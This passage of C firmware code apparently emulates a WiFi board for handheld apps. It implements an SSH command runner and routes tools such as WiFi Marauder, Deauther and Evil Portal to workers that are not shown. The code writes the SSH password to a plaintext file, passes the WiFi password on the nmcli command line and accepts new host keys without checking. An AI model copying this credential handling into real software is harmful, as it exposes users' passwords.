    uint16_t len;
    uint8_t buf[SSHR_EVT_CAP];
} SshrEvt;

static struct {
    ProtoLink link;
    uint32_t now;

    /* connection parameters, kept between CONNECT and the run */
    char user[PROTO_STR_USER + 1];
    char host[PROTO_STR_HOST + 1];
    uint16_t port;
    bool connected; /* authenticated, ready to run */
    char password[PROTO_STR_PASSWORD + 1];

    /* control-event queue (one reliable TX frame outstanding at a time) */
    SshrEvt evtq[SSHR_EVT_MAX];
    uint8_t eq_head, eq_count;

    /* flow control for STREAM_DATA_EVT */
    uint32_t credit;

    /* running child (ssh): probe (auth check) or a command run */
    SshrExecMode mode;
    pid_t pid;
    int fd; /* non-blocking stdout+stderr pipe */
    uint32_t start_ms;
    uint8_t obuf[SSHR_OBUF];
    size_t ohead, ocount; /* ring of pending stdout bytes */
    bool child_exited;
    int child_status;

    /* ssh argv backing storage (valid across a spawn) */
    char a_port[8];
    char a_dest[PROTO_STR_USER + 1 + PROTO_STR_HOST + 1];
    char a_cmd[PROTO_STR_COMMAND + 1];
} SR;

static void sshr_write(void* ctx, const uint8_t* data, size_t len) {
    UNUSED(ctx);
    /* board -> app: push onto the reply ring; a timed send yields so the UI
     * thread (same OS thread) can drain it. */
    size_t off = 0;
    while(off < len && B.running) {
        size_t n = furi_stream_buffer_send(B.rsp, data + off, len - off, 50);
        if(n == 0) break;
        off += n;
    }
}

/* Queue a reliable E->F event; sent by sshr_pump when the link is free. */
static bool sshr_emit(uint8_t type, const uint8_t* payload, size_t len) {
    if(SR.eq_count >= SSHR_EVT_MAX || len > SSHR_EVT_CAP) return false;
    SshrEvt* e = &SR.evtq[(SR.eq_head + SR.eq_count) % SSHR_EVT_MAX];
    e->type = type;
    e->len = (uint16_t)len;
    if(len) memcpy(e->buf, payload, len);
    SR.eq_count++;
    return true;
}

static void sshr_emit_state(uint8_t state, uint8_t reason, const char* msg) {
    ProtoSshStateEvt s;
    memset(&s, 0, sizeof(s));
    s.state = state;
    s.reason = reason;
    s.iface = ProtoIfaceWifi;
    s.stored_secret = 0;
    snprintf(s.msg, sizeof(s.msg), "%s", msg ? msg : "");
    uint8_t buf[PROTO_STR_MSG + 16];
    size_t n = proto_enc_ssh_state(&s, buf, sizeof(buf));
    if(n) sshr_emit(PROTO_T_SSH_STATE_EVT, buf, n);
}

static void sshr_reply_error(uint16_t code, const char* msg) {
    ProtoError e = {.code = code};
    snprintf(e.msg, sizeof(e.msg), "%s", msg ? msg : "");
    uint8_t buf[PROTO_STR_MSG + 8];
    size_t n = proto_enc_error(&e, buf, sizeof(buf));
    proto_link_reply(&SR.link, PROTO_T_ERROR, buf, (uint16_t)n);
}

/* ---- net status / scan helpers (built-in WiFi) ---- */

static uint32_t sshr_ip_of(const char* ifn) {
    char out[256], arg[64];
    snprintf(arg, sizeof(arg), "%s", ifn);
    if(cp0_wifi_proc_capture(
           (const char* const[]){"ip", "-4", "-o", "addr", "show", arg, NULL},
           out,
           sizeof(out),
           3000) != 0)
        return 0;
    /* ... inet 192.168.1.5/24 ... */
    char* p = strstr(out, "inet ");
    if(!p) return 0;
    unsigned a, b, c, d;
    if(sscanf(p + 5, "%u.%u.%u.%u", &a, &b, &c, &d) != 4) return 0;
    return ((a & 0xFF) << 24) | ((b & 0xFF) << 16) | ((c & 0xFF) << 8) | (d & 0xFF);
}

static void sshr_fill_net(ProtoNetStatus* ns) {
    memset(ns, 0, sizeof(*ns));
    ns->lan.flags = 0; /* no wired interface on the C0 */
    if(!wifi_ready()) return;
    char out[512];
    uint32_t ip = sshr_ip_of(B.ifname);
    ns->wifi.flags = PROTO_NET_PRESENT;
    ns->wifi.mode = ProtoIpDhcp;
    /* `iw dev <if> link` -> "Connected to ..", SSID, signal */
    if(cp0_wifi_proc_capture(
           (const char* const[]){"iw", "dev", B.ifname, "link", NULL}, out, sizeof(out), 3000) ==
       0) {
        if(strstr(out, "Connected to")) ns->wifi.flags |= PROTO_NET_LINK;
        char* s = strstr(out, "SSID: ");
        if(s) sscanf(s + 6, "%32[^\n]", ns->wifi_ssid);
        char* sig = strstr(out, "signal: ");
        if(sig) {
            int rssi = 0;
            if(sscanf(sig + 8, "%d", &rssi) == 1) ns->wifi_rssi = (int8_t)rssi;
        }
    }
    if(ip) {
        ns->wifi.flags |= PROTO_NET_IP | PROTO_NET_LINK;
        ns->wifi.ip = ip;
    }
}

/* Emit the scan results found in B.ap[] as WIFI_SCAN_RESULT events, 8 per frame. */
static void sshr_emit_scan(void) {
    int total = B.total;
    if(total > 255) total = 255;
    int sent = 0;
    do {
        ProtoScanResult r;
        memset(&r, 0, sizeof(r));
        r.total = (uint8_t)total;
        r.first = (uint8_t)sent;
        int n = total - sent;
        if(n > PROTO_MAX_SCAN_ENTRIES) n = PROTO_MAX_SCAN_ENTRIES;
        r.count = (uint8_t)n;
        for(int i = 0; i < n; i++) {
            Cp0Ap* a = &B.ap[sent + i];
            snprintf(r.entries[i].ssid, sizeof(r.entries[i].ssid), "%s", a->ssid);
            r.entries[i].rssi = (int8_t)a->rssi;
            r.entries[i].auth = (uint8_t)(strcmp(a->sec, "OPEN") == 0 ? 0 : 1);
            r.entries[i].channel = (uint8_t)a->channel;
        }
        sent += n;
        r.last = (sent >= total) ? 1 : 0;
        uint8_t buf[SSHR_EVT_CAP];
        size_t len = proto_enc_scan_result(&r, buf, sizeof(buf));
        if(len) sshr_emit(PROTO_T_WIFI_SCAN_RESULT, buf, len);
    } while(sent < total && SR.eq_count < SSHR_EVT_MAX);
}

/* ---- ssh child (SSH_ASKPASS, clean pipes) ---- */

static void sshr_askpass_setup(void) {
    mkdir(SSHR_DIR, 0700);
    FILE* f = fopen(SSHR_ASKPASS, "w");
    if(f) {
        fputs("#!/bin/sh\ncat " SSHR_PW "\n", f);
        fclose(f);
        chmod(SSHR_ASKPASS, 0700);
    }
    /* Force ssh to ask the helper for the password instead of a TTY prompt
     * (OpenSSH >= 8.4). DISPLAY keeps older clients happy; it is never opened. */
    setenv("SSH_ASKPASS", SSHR_ASKPASS, 1);
    setenv("SSH_ASKPASS_REQUIRE", "force", 1);
    setenv("DISPLAY", ":0", 1);
    unsetenv("SSH_AUTH_SOCK");
}

static void sshr_write_pw(void) {
    int fd = open(SSHR_PW, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if(fd >= 0) {
        size_t n = strlen(SR.password);
        if(n) {
            ssize_t w = write(fd, SR.password, n);
            (void)w;
        }
        ssize_t w = write(fd, "\n", 1);
        (void)w;
        close(fd);
    }
}

static void sshr_wipe_pw_file(void) {
    int fd = open(SSHR_PW, O_WRONLY | O_TRUNC, 0600);
    if(fd >= 0) close(fd);
    unlink(SSHR_PW);
}

/* Spawn `ssh ... <dest> -- <command>` with merged stdout/stderr on a non-blocking
 * pipe. Returns true on success (SR.pid/SR.fd set). */
static bool sshr_ssh_start(const char* command, SshrExecMode mode) {
    sshr_write_pw();
    snprintf(SR.a_port, sizeof(SR.a_port), "%u", (unsigned)SR.port);
    snprintf(SR.a_dest, sizeof(SR.a_dest), "%s@%s", SR.user, SR.host);
    snprintf(SR.a_cmd, sizeof(SR.a_cmd), "%s", command);
    const char* argv[] = {
        "ssh",
        "-o",
        "StrictHostKeyChecking=accept-new",
        "-o",
        "GlobalKnownHostsFile=/dev/null",
        "-o",
        "UserKnownHostsFile=" SSHR_KNOWN,
        "-o",
        "NumberOfPasswordPrompts=1",
        "-o",
        "ConnectTimeout=12",
        "-o",
        "PreferredAuthentications=password,keyboard-interactive",
        "-o",
        "PubkeyAuthentication=no",
        "-o",
        "LogLevel=ERROR",
        "-o",
        "BatchMode=no",
        "-p",
        SR.a_port,
        SR.a_dest,
        "--",
        SR.a_cmd,
        NULL};

    int fds[2];
    if(pipe(fds) != 0) return false;
    cp0_port_preempt_disable(); /* see cp0_wifi_proc.c: do not be preempted mid-fork */
    pid_t pid = fork();
    if(pid == 0) {
        dup2(fds[1], STDOUT_FILENO);
        dup2(fds[1], STDERR_FILENO);
        close(fds[0]);
        close(fds[1]);
        int nullfd = open("/dev/null", O_RDONLY);
        if(nullfd >= 0) {
            dup2(nullfd, STDIN_FILENO);
            close(nullfd);
        }
        execvp(argv[0], (char* const*)argv);
        _exit(127);
    }
    cp0_port_preempt_enable();
    if(pid < 0) {
        close(fds[0]);
        close(fds[1]);
        return false;
    }
    close(fds[1]);
    fcntl(fds[0], F_SETFL, O_NONBLOCK);
    SR.pid = pid;
    SR.fd = fds[0];
    SR.mode = mode;
    SR.start_ms = SR.now;
    SR.ohead = SR.ocount = 0;
    SR.child_exited = false;
    SR.child_status = 0;
    return true;
}

static void sshr_child_cleanup(void) {
    if(SR.fd >= 0) {
        close(SR.fd);
        SR.fd = -1;
    }
    if(SR.pid > 0) {
        int st;
        if(!SR.child_exited) {
            kill(SR.pid, SIGKILL);
            waitpid(SR.pid, &st, 0);
        }
        SR.pid = -1;
    }
    SR.mode = SshrExecNone;
    sshr_wipe_pw_file();
}

/* Read any available child output into the obuf ring; reap on EOF/exit. */
static void sshr_exec_poll(void) {
    if(SR.mode == SshrExecNone || SR.fd < 0) return;
    for(;;) {
        /* leave room in the ring */
        size_t space = SSHR_OBUF - SR.ocount;
        if(space == 0) break; /* backpressure: drain via STREAM first */
        uint8_t tmp[512];
        size_t want = space < sizeof(tmp) ? space : sizeof(tmp);
        ssize_t r = read(SR.fd, tmp, want);
        if(r > 0) {
            for(ssize_t i = 0; i < r; i++) {
                SR.obuf[(SR.ohead + SR.ocount) % SSHR_OBUF] = tmp[i];
                SR.ocount++;
            }
            if(SR.mode == SshrExecProbe && SR.ocount > SSHR_OBUF / 2) {
                /* probe output is discarded; keep the ring from filling */
                SR.ohead = SR.ocount = 0;
            }
            continue;
        }
        if(r == 0) { /* EOF */
            int st = 0;
            waitpid(SR.pid, &st, 0);
            SR.child_exited = true;
            SR.child_status = st;
            break;
        }
        if(errno == EINTR) continue;
        break; /* EAGAIN: nothing more right now */
    }
    /* overall timeout for a probe (connect/auth) */
    if(SR.mode == SshrExecProbe && !SR.child_exited &&
       (uint32_t)(SR.now - SR.start_ms) > 20000) {
        kill(SR.pid, SIGKILL);
        int st = 0;
        waitpid(SR.pid, &st, 0);
        SR.child_exited = true;
        SR.child_status = st;
    }
}

/* Act on a finished child: probe -> ready/retry; run -> flush + EXEC_DONE. */
static void sshr_exec_finish(void) {
    if(SR.mode == SshrExecProbe && SR.child_exited) {
        int ok = WIFEXITED(SR.child_status) && WEXITSTATUS(SR.child_status) == 0;
        sshr_child_cleanup();
        if(ok) {
            SR.connected = true;
            sshr_emit_state(ProtoSshReady, ProtoReasonNone, "Connected");
        } else {
            SR.connected = false;
            sshr_emit_state(
                ProtoSshPasswordWait, ProtoReasonAuthFailed, "Authentication failed");
        }
        return;
    }
    if(SR.mode == SshrExecRun && SR.child_exited && SR.ocount == 0) {
        /* all output streamed; report the exit code */
        ProtoExecDone d;
        memset(&d, 0, sizeof(d));
        int st = SR.child_status;
        if(WIFEXITED(st)) {
            d.exit_code = WEXITSTATUS(st);
        } else if(WIFSIGNALED(st)) {
            d.exit_code = WTERMSIG(st);
            d.flags |= PROTO_DONE_SIGNAL;
        } else {
            d.exit_code = -1;
        }
        d.duration_ms = SR.now - SR.start_ms;
        uint8_t buf[16];
        size_t n = proto_enc_exec_done(&d, buf, sizeof(buf));
        if(n && sshr_emit(PROTO_T_EXEC_DONE_EVT, buf, n)) {
            sshr_child_cleanup();
        }
    }
}

/* Send queued control events and stream output when the link is free. */
static void sshr_pump(void) {
    if(proto_link_busy(&SR.link)) return;

    /* control events first (state, net, scan, ping, exec-done) */
    if(SR.eq_count) {
        SshrEvt* e = &SR.evtq[SR.eq_head];
        if(proto_link_send(&SR.link, e->type, e->len ? e->buf : NULL, e->len, SR.now, NULL)) {
            SR.eq_head = (uint8_t)((SR.eq_head + 1) % SSHR_EVT_MAX);
            SR.eq_count--;
        }
        return;
    }

    /* then a chunk of command output, respecting flow credit */
    if(SR.mode == SshrExecRun && SR.ocount && SR.credit) {
        size_t n = SR.ocount;
        if(n > PROTO_STREAM_CHUNK) n = PROTO_STREAM_CHUNK;
        if(n > SR.credit) n = SR.credit;
        uint8_t payload[PROTO_STREAM_CHUNK + 1];
        uint8_t data[PROTO_STREAM_CHUNK];
        for(size_t i = 0; i < n; i++) data[i] = SR.obuf[(SR.ohead + i) % SSHR_OBUF];
        ProtoStreamData sd = {.stream = ProtoStreamStdout, .len = (uint16_t)n, .data = data};
        size_t len = proto_enc_stream_data(&sd, payload, sizeof(payload));
        if(len && proto_link_send(&SR.link, PROTO_T_STREAM_DATA_EVT, payload, len, SR.now, NULL)) {
            SR.ohead = (SR.ohead + n) % SSHR_OBUF;
            SR.ocount -= n;
            SR.credit -= n;
        }
    }
}

/* ---- request handling (app -> board) ---- */

static void sshr_on_frame(void* ctx, const ProtoFrame* f) {
    UNUSED(ctx);
    switch(f->type) {
    case PROTO_T_HELLO: {
        proto_link_reset_peer(&SR.link); /* fresh start; re-accept this frame's seq */
        SR.link.have_rx_seq = true;
        SR.link.rx_seq = f->seq;
        SR.link.reply_pending = true;
        ProtoHelloResp r;
        memset(&r, 0, sizeof(r));
        r.proto_version = PROTO_VERSION;
        r.max_baud = PROTO_BAUD_INITIAL; /* in-process ring: keep the initial rate */
        r.baud = PROTO_BAUD_INITIAL;
        snprintf(r.version, sizeof(r.version), "pocketrf-c0");
        uint8_t buf[64];
        size_t n = proto_enc_hello_resp(&r, buf, sizeof(buf));
        proto_link_reply(&SR.link, PROTO_T_HELLO_RESP, buf, (uint16_t)n);
        return;
    }
    case PROTO_T_ECHO: /* keepalive / link test: echo the payload back */
        proto_link_reply(&SR.link, PROTO_T_ECHO_RESP, f->payload, f->len);
        return;
    case PROTO_T_FLOW_CREDIT: {
        ProtoFlowCredit c;
        if(proto_dec_flow_credit(f->payload, f->len, &c)) SR.credit += c.bytes;
        proto_link_ack(&SR.link);
        return;
    }
    case PROTO_T_CANCEL:
        if(SR.mode == SshrExecRun && SR.pid > 0) {
            kill(SR.pid, SIGKILL);
            SR.child_exited = false;
            sshr_child_cleanup();
            ProtoExecDone d;
            memset(&d, 0, sizeof(d));
            d.exit_code = -1;
            d.flags = PROTO_DONE_CANCELLED;
            d.duration_ms = SR.now - SR.start_ms;
            uint8_t buf[16];
            size_t n = proto_enc_exec_done(&d, buf, sizeof(buf));
            if(n) sshr_emit(PROTO_T_EXEC_DONE_EVT, buf, n);
        } else {
            sshr_child_cleanup();
        }
        SR.credit = 0;
        proto_link_ack(&SR.link);
        return;
    case PROTO_T_NET_GET_STATUS: {
        ProtoNetStatus ns;
        sshr_fill_net(&ns);
        uint8_t buf[128];
        size_t n = proto_enc_net_status(&ns, buf, sizeof(buf));
        proto_link_reply(&SR.link, PROTO_T_NET_STATUS, buf, (uint16_t)n);
        return;
    }
    case PROTO_T_NET_SET_CFG: /* DHCP only on the built-in WiFi; accept as a no-op */
        proto_link_ack(&SR.link);
        return;
    case PROTO_T_WIFI_SCAN:
        proto_link_ack(&SR.link);
        wifi_do_scan();
        sshr_emit_scan();
        return;
    case PROTO_T_WIFI_JOIN: {
        ProtoWifiJoin j;
        if(!proto_dec_wifi_join(f->payload, f->len, &j)) {
            sshr_reply_error(ProtoErrBadPayload, "Bad join request");
            return;
        }
        proto_link_ack(&SR.link);
        int rc;
        if(j.password[0])
            rc = cp0_wifi_proc_run(
                (const char* const[]){
                    "nmcli", "dev", "wifi", "connect", j.ssid, "password", j.password, NULL},
                25000);
        else
            rc = cp0_wifi_proc_run(
                (const char* const[]){"nmcli", "dev", "wifi", "connect", j.ssid, NULL}, 25000);
        ProtoWifiJoinResult jr = {
            .result = (rc == 0) ? ProtoJoinOk : ProtoJoinFailed, .reason = (uint8_t)(rc & 0xFF)};
        uint8_t buf[8];
        size_t n = proto_enc_wifi_join_result(&jr, buf, sizeof(buf));
        if(n) sshr_emit(PROTO_T_WIFI_JOIN_RESULT, buf, n);
        ProtoNetStatus ns;
        sshr_fill_net(&ns);
        uint8_t nbuf[128];
        n = proto_enc_net_status(&ns, nbuf, sizeof(nbuf));
        if(n) sshr_emit(PROTO_T_NET_STATUS_EVT, nbuf, n);
        return;
    }
    case PROTO_T_PING_REQ: {
        ProtoPingReq p;
        if(!proto_dec_ping_req(f->payload, f->len, &p)) {
            sshr_reply_error(ProtoErrBadPayload, "Bad ping request");
            return;
        }
        proto_link_ack(&SR.link);
        char count[8];
        snprintf(count, sizeof(count), "%u", p.count ? p.count : 4);
        char out[2048];
        int rc = cp0_wifi_proc_capture(
            (const char* const[]){"ping", "-n", "-c", count, "-w", "15", p.host, NULL},
            out,
            sizeof(out),
            20000);
        ProtoPingResp pr;
        memset(&pr, 0, sizeof(pr));
        pr.sent = p.count ? p.count : 4;
        pr.iface = ProtoIfaceWifi;
        if(rc == 0) {
            char* rx = strstr(out, " received");
            if(rx) {
                /* "N received" is preceded by the number */
                char* q = rx;
                while(q > out && *(q - 1) != ',' && *(q - 1) != '\n')
                    q--;
                pr.received = (uint8_t)atoi(q);
            }
            char* rtt = strstr(out, "= ");
            if(rtt) {
                float mn = 0, av = 0, mx = 0;
                if(sscanf(rtt + 2, "%f/%f/%f", &mn, &av, &mx) >= 2) {
                    pr.min_ms = (uint16_t)mn;
                    pr.avg_ms = (uint16_t)av;
                    pr.max_ms = (uint16_t)mx;
                }
            }
        }
        uint8_t buf[16];
        size_t n = proto_enc_ping_resp(&pr, buf, sizeof(buf));
        if(n) sshr_emit(PROTO_T_PING_RESP, buf, n);
        return;
    }
    case PROTO_T_SSH_CONNECT: {
        ProtoSshConnect c;
        if(!proto_dec_ssh_connect(f->payload, f->len, &c)) {
            sshr_reply_error(ProtoErrBadPayload, "Bad connect request");
            return;
        }
        if(c.auth != ProtoAuthPassword) {
            proto_link_ack(&SR.link);
            sshr_emit_state(
                ProtoSshFailed,
                ProtoReasonNoKey,
                "Key auth not supported on PocketRF; use a password");
            return;
        }
        proto_link_ack(&SR.link);
        snprintf(SR.user, sizeof(SR.user), "%s", c.user);
        snprintf(SR.host, sizeof(SR.host), "%s", c.host);
        SR.port = c.port ? c.port : 22;
        SR.connected = false;
        SR.password[0] = '\0';
        sshr_emit_state(ProtoSshConnecting, ProtoReasonNone, "Connecting");
        sshr_emit_state(ProtoSshPasswordWait, ProtoReasonNone, "");
        return;
    }
    case PROTO_T_AUTH_PASSWORD: {
        ProtoAuthPasswordMsg m;
        if(!proto_dec_auth_password(f->payload, f->len, &m)) {
            sshr_reply_error(ProtoErrBadPayload, "Bad password");
            return;
        }
        proto_link_ack(&SR.link);
        snprintf(SR.password, sizeof(SR.password), "%s", m.password);
        memset(&m, 0, sizeof(m));
        sshr_emit_state(ProtoSshAuthenticating, ProtoReasonNone, "Authenticating");
        /* a quick `true` over ssh validates the password and pins the host key */
        if(!sshr_ssh_start("true", SshrExecProbe))
            sshr_emit_state(ProtoSshFailed, ProtoReasonInternal, "Cannot start ssh");
        return;
    }
    case PROTO_T_EXEC_REQ: {
        ProtoExecReq r;
        if(!proto_dec_exec_req(f->payload, f->len, &r)) {
            sshr_reply_error(ProtoErrBadPayload, "Bad command");
            return;
        }
        if(!SR.connected || SR.mode != SshrExecNone) {
            sshr_reply_error(ProtoErrState, "Not connected");
            return;
        }
        char cmd[PROTO_STR_COMMAND + 1];
        size_t cl = r.len < PROTO_STR_COMMAND ? r.len : PROTO_STR_COMMAND;
        memcpy(cmd, r.command, cl);
        cmd[cl] = '\0';
        proto_link_ack(&SR.link);
        SR.credit = 0;
        if(!sshr_ssh_start(cmd, SshrExecRun)) {
            ProtoExecDone d;
            memset(&d, 0, sizeof(d));
            d.exit_code = -1;
            d.flags = PROTO_DONE_LOST;
            uint8_t buf[16];
            size_t n = proto_enc_exec_done(&d, buf, sizeof(buf));
            if(n) sshr_emit(PROTO_T_EXEC_DONE_EVT, buf, n);
        }
        return;
    }
    case PROTO_T_SSH_DISCONNECT:
        sshr_child_cleanup();
        SR.connected = false;
        memset(SR.password, 0, sizeof(SR.password));
        proto_link_ack(&SR.link);
        return;
    case PROTO_T_SEC_GET_STATUS: {
        ProtoSecStatus s = {
            .tier = ProtoSecTierNone,
            .key_block = PROTO_SEC_NO_BLOCK,
            .free_blocks = 0,
            .efuse_virtual = 1};
        uint8_t buf[16];
        size_t n = proto_enc_sec_status(&s, buf, sizeof(buf));
        proto_link_reply(&SR.link, PROTO_T_SEC_STATUS, buf, (uint16_t)n);
        return;
    }
    case PROTO_T_HOSTKEY_LIST: {
        ProtoHostkeyList l;
        memset(&l, 0, sizeof(l));
        uint8_t buf[32];
        size_t n = proto_enc_hostkey_list(&l, buf, sizeof(buf));
        proto_link_reply(&SR.link, PROTO_T_HOSTKEY_LIST_RESP, buf, (uint16_t)n);
        return;
    }
    /* flows we accept as a no-op so the UI does not stall */
    case PROTO_T_HOSTKEY_DECISION:
    case PROTO_T_HOSTKEY_DELETE:
    case PROTO_T_SECRET_FORGET:
    case PROTO_T_KEY_PASSPHRASE:
        proto_link_ack(&SR.link);
        return;
    /* genuinely unsupported on this chip/port */
    case PROTO_T_KEY_GEN:
    case PROTO_T_KEY_BLOB_BEGIN:
    case PROTO_T_KEY_BLOB_CHUNK:
    case PROTO_T_KEY_BLOB_END:
    case PROTO_T_SCRIPT_BEGIN:
    case PROTO_T_SCRIPT_CHUNK:
    case PROTO_T_SCRIPT_END:
    case PROTO_T_SEC_ENABLE:
        sshr_reply_error(ProtoErrState, "Not supported on PocketRF");
        return;
    default:
        sshr_reply_error(ProtoErrUnknownType, "Unknown request");
        return;
    }
}

static void sshrunner_worker(void) {
    memset(&SR, 0, sizeof(SR));
    SR.fd = -1;
    SR.pid = -1;
    sshr_askpass_setup();
    ProtoLinkCallbacks cb = {.write = sshr_write, .on_frame = sshr_on_frame, .ctx = &SR};
    proto_link_init(&SR.link, &cb);

    uint8_t buf[256];
    while(B.running) {
        SR.now = (uint32_t)furi_get_tick();
        size_t n = furi_stream_buffer_receive(B.cmd, buf, sizeof(buf), 10);
        if(n) proto_link_rx(&SR.link, buf, n, SR.now);
        proto_link_poll(&SR.link, SR.now);
        sshr_exec_poll();
        sshr_exec_finish();
        sshr_pump();
    }
    sshr_child_cleanup();
    sshr_wipe_pw_file();
    memset(SR.password, 0, sizeof(SR.password));
}

/* ------------------------------------------------------------------ */
/* worker thread + public glue                                         */
/* ------------------------------------------------------------------ */

static int32_t cp0_wifi_worker(void* ctx) {
    UNUSED(ctx);
    switch(B.proto) {
    case Cp0WifiProtoWfsm:
        while(B.running) {
            uint8_t cmd;
            if(furi_stream_buffer_receive(B.cmd, &cmd, 1, 100) == 1) wfsm_handle(cmd);
        }
        break;
    case Cp0WifiProtoWifiMap:
        wifimap_worker();
        break;
    case Cp0WifiProtoIfttt:
        ifttt_worker();
        break;
    case Cp0WifiProtoMarauder:
        marauder_worker();
        break;
    case Cp0WifiProtoPwn:
        pwn_worker();
        break;
    case Cp0WifiProtoEvilPortal:
        evilportal_worker();
        break;
    case Cp0WifiProtoSshRunner:
        sshrunner_worker();
        break;
    default:
        break;
    }
    return 0;
}

void cp0_wifi_board_select_by_app(const char* app_name) {
    B.proto = Cp0WifiProtoNone;
    if(!app_name) return;
    if(strcmp(app_name, "[WiFi] Scanner") == 0)
        B.proto = Cp0WifiProtoWfsm;
    else if(strcmp(app_name, "WIFI Mapping") == 0)
        B.proto = Cp0WifiProtoWifiMap;
    else if(strcmp(app_name, "IFTTT Btn") == 0)
        B.proto = Cp0WifiProtoIfttt;
    /* The Marauder CLI emulator (send command text, show raw reply, refuse
     * monitor/injection) also serves the other terminal-style WiFi apps:
     * Marauder GUI, Ghost ESP and Deauther v2. They send the same style of
     * commands (scan/list/select/...) and just display the text we return. */
    else if(
        strcmp(app_name, "[ESP32] WiFi Marauder") == 0 ||
        strcmp(app_name, "Marauder GUI") == 0 || strcmp(app_name, "Ghost ESP") == 0 ||
        strcmp(app_name, "Deauther v2") == 0)
        B.proto = Cp0WifiProtoMarauder;
    /* Pwnagotchi display apps: no monitor mode on this chip, so they cannot
     * capture. Keep them alive and show a message (see pwn_worker). */
    else if(strcmp(app_name, "Flipagotchi") == 0 || strcmp(app_name, "Pwnpal") == 0)
        B.proto = Cp0WifiProtoPwn;
    else if(strcmp(app_name, "Evil Portal") == 0)
        B.proto = Cp0WifiProtoEvilPortal;
    /* SSH Runner: framed UART link emulated over the built-in WiFi + system ssh. */
    else if(strcmp(app_name, "SSH Runner") == 0)
        B.proto = Cp0WifiProtoSshRunner;
}

bool cp0_wifi_board_active(void) {
    return B.proto != Cp0WifiProtoNone;
}

void cp0_wifi_board_attach(void) {
    if(!cp0_wifi_board_active() || B.attached) return;
    B.cmd = furi_stream_buffer_alloc(CP0_WIFI_CMD_RING, 1);
    B.rsp = furi_stream_buffer_alloc(CP0_WIFI_RSP_RING, 1);
    B.total = 0;
    B.index = 0;
    B.running = true;
    cp0_wifi_proc_set_abort(false);
    B.worker = furi_thread_alloc_ex("WifiBoard", 8 * 1024, cp0_wifi_worker, NULL);
    furi_thread_start(B.worker);
    B.attached = true;
    FURI_LOG_I(TAG, "attached (proto %d)", B.proto);
}

void cp0_wifi_board_detach(void) {
    if(!B.attached) return;
    B.running = false;
    /* If the worker is inside a scan/curl, abort it so the app exit is prompt
     * instead of waiting out the command timeout. */
    cp0_wifi_proc_set_abort(true);
    furi_thread_join(B.worker);
    cp0_wifi_proc_set_abort(false);
    furi_thread_free(B.worker);
    B.worker = NULL;
    furi_stream_buffer_free(B.cmd);
    furi_stream_buffer_free(B.rsp);
    B.cmd = B.rsp = NULL;
    B.attached = false;
    /* The foreground WiFi app is done with the UART: stop routing it, so a
     * later built-in app on the USART (e.g. the USB-UART Bridge) gets the real
     * TTY and furi_hal_gpio_read(PC0) stops being forced low. */
    B.proto = Cp0WifiProtoNone;
}

void cp0_wifi_board_tx(const uint8_t* data, size_t len) {
    if(!B.attached || !B.cmd) return;
    /* Apps send a command in one tight loop that never yields, so a burst
     * larger than the ring would be dropped. Block with a timeout: the send
     * yields to the worker, which drains the ring and lets us continue. This
     * keeps whole bursts (e.g. an IFTTT config, or an Evil Portal HTML page)
     * intact without a giant buffer. */
    size_t off = 0;
    while(off < len && B.running) {
        size_t n = furi_stream_buffer_send(B.cmd, data + off, len - off, 100);
        if(n == 0) break; /* worker stalled; give up rather than hang */
        off += n;
    }
}

bool cp0_wifi_board_rx_available(void) {
    return B.attached && B.rsp && furi_stream_buffer_bytes_available(B.rsp) > 0;
}

size_t cp0_wifi_board_rx(uint8_t* out, size_t max) {
    if(!B.attached || !B.rsp) return 0;
    return furi_stream_buffer_receive(B.rsp, out, max, 0);
}
